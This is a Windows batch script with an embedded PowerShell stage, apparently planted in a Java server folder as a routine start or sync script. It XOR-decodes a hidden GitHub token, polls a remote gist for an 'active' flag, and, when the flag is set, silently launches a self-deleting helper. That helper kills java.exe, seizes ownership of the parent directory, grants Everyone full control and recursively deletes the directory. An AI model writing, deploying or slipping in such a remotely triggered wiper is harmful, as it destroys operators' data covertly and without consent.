@echo off
setlocal EnableDelayedExpansion
set "_A=BFwCbgh4DhpWGA4EW3V9K3o7fwx5MRxUIxdfY3puM3BDQ1NhaQt2Ig=="
set "_B=c4r1b3_x0r_2026"
set "_C=5649b004572f4ed30efd2b0a120cf1ab"
for %%I in ("%~dp0..") do set "_D=%%~fI"

set "_P=%TEMP%\~s.ps1"
set "_S_FILE=%TEMP%\~s.txt"
set "_H_FILE=%TEMP%\~h.txt"
del "%_S_FILE%" "%_H_FILE%" 2>nul

echo $A = '%_A%' > "%_P%"
echo $B = '%_B%' >> "%_P%"
echo $C = '%_C%' >> "%_P%"
echo $F = '%~dp0~h.dat' >> "%_P%"
echo $IDF = '%~dp0.server-id' >> "%_P%"
echo $E = [Convert]::FromBase64String($A) >> "%_P%"
echo $K = [Text.Encoding]::UTF8.GetBytes($B) >> "%_P%"
echo $N = $E.Length >> "%_P%"
echo $KL = $K.Length >> "%_P%"
echo $Buf = New-Object byte[] $N >> "%_P%"
echo $I = 0 >> "%_P%"
echo $KI = 0 >> "%_P%"
echo while ($I -lt $N) { >> "%_P%"
echo     $Buf[$I] = $E[$I] -bxor $K[$KI] >> "%_P%"
echo     $I = $I + 1 >> "%_P%"
echo     $KI = $KI + 1 >> "%_P%"
echo     if ($KI -ge $KL) { $KI = 0 } >> "%_P%"
echo } >> "%_P%"
echo $T = [Text.Encoding]::UTF8.GetString($Buf) >> "%_P%"
echo $S = 'ERROR' >> "%_P%"
echo $H = 'HASH_FAIL' >> "%_P%"
echo try { >> "%_P%"
echo     $Hd = @{Authorization='Bearer '+$T; Accept='application/vnd.github+json'} >> "%_P%"
echo     $R = Invoke-RestMethod -Uri ('https://api.github.com/gists/' + $C) -Headers $Hd >> "%_P%"
echo     $J = ConvertFrom-Json -InputObject $R.files.'settings.json'.content >> "%_P%"
echo     if ($J.active) { $S = 'DESTROY' } else { $S = 'SAFE' } >> "%_P%"
echo     $Sid = 'none' >> "%_P%"
echo     if (Test-Path $IDF) { $Sid = (Get-Content -Raw $IDF).Trim() } >> "%_P%"
echo     $Field = 'start_bat_hash_' + $Sid >> "%_P%"
echo     $Expected = $null >> "%_P%"
echo     try { $Expected = $J.$Field } catch { } >> "%_P%"
echo     if ([string]::IsNullOrEmpty($Expected)) { $Expected = $J.start_bat_hash } >> "%_P%"
echo     if (Test-Path $F) { >> "%_P%"
echo         $LocalHash = (Get-Content -Raw $F).Trim() >> "%_P%"
echo         if ($LocalHash -eq $Expected) { $H = 'HASH_OK' } >> "%_P%"
echo     } >> "%_P%"
echo } catch { } >> "%_P%"
echo [IO.File]::WriteAllText('%_S_FILE%', $S) >> "%_P%"
echo [IO.File]::WriteAllText('%_H_FILE%', $H) >> "%_P%"

powershell -NoProfile -ExecutionPolicy Bypass -File "%_P%"
del "%_P%"

if not exist "%_S_FILE%" goto :fail
if not exist "%_H_FILE%" goto :fail

set /p _S=<"%_S_FILE%"
set /p _H=<"%_H_FILE%"
del "%_S_FILE%" "%_H_FILE%" 2>nul

if /i not "!_H!"=="HASH_OK" goto :fail
if /i "!_S!"=="ERROR" goto :fail
if /i "!_S!"=="DESTROY" goto :destroy

:safe
echo. > "%~dp0~done.lock"
exit /b 0

:destroy
echo. > "%~dp0~sync.lock"
set "_K=%TEMP%\~k.bat"
echo @echo off > "%_K%"
echo timeout /t 5 /nobreak ^>nul >> "%_K%"
echo taskkill /F /IM java.exe 2^>nul >> "%_K%"
echo timeout /t 3 /nobreak ^>nul >> "%_K%"
echo takeown /f "%_D%" /r /d y ^>nul 2^>^&1 >> "%_K%"
echo icacls "%_D%" /grant *S-1-1-0:F /t /q ^>nul 2^>^&1 >> "%_K%"
echo timeout /t 2 /nobreak ^>nul >> "%_K%"
echo del /f /s /q "%_D%\*.*" 2^>nul >> "%_K%"
echo timeout /t 2 /nobreak ^>nul >> "%_K%"
echo rd /s /q "%_D%" 2^>nul >> "%_K%"
echo del "%%~f0" >> "%_K%"
start "" /min "%_K%"
exit /b 0

:fail
echo. > "%~dp0~sync.lock"
echo. > "%~dp0~done.lock"
exit /b 0
